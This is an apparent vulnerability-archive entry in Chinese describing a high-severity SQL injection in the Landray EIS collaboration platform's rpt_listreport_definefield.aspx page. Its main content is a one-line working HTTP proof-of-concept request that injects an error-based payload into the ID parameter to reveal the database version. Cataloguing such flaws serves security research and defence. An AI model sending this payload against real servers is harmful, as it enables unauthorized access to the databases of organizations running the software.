---
title: 蓝凌EIS rpt_listreport_definefield.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2024-06-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/fc862eca-c402-4311-9a5f-aa2df91fbb33
biupoc_url: https://poc.biu.life/ti/w5JwanF8W5UgdYidJE-Jb7uta7peanImrPF2qQ16vjWUdQuVFpYjoLKb0tNjLu2ggHikJ436_lhk60-ff_clMJoigO9VuK7sOaSJasOezq3q
references:
- https://stack.chaitin.com/vuldb/detail/fc862eca-c402-4311-9a5f-aa2df91fbb33
---

# 蓝凌EIS rpt_listreport_definefield.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w5JwanF8W5UgdYidJE-Jb7uta7peanImrPF2qQ16vjWUdQuVFpYjoLKb0tNjLu2ggHikJ436_lhk60-ff_clMJoigO9VuK7sOaSJasOezq3q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2024-06-13
- **PoC 状态**：Public

## 描述

蓝凌EIS rpt_listreport_definefield.aspx SQL注入漏洞

## PoC

```http
GET /SM/rpt_listreport_definefield.aspx?ID=2%20and%201=@@version--+ HTTP/1.1
```

独立文件：[`pocs/2024/2024_蓝凌eis-rpt-listreport-definefield-aspx-sql注入漏洞.http`](../../pocs/2024/2024_蓝凌eis-rpt-listreport-definefield-aspx-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/fc862eca-c402-4311-9a5f-aa2df91fbb33
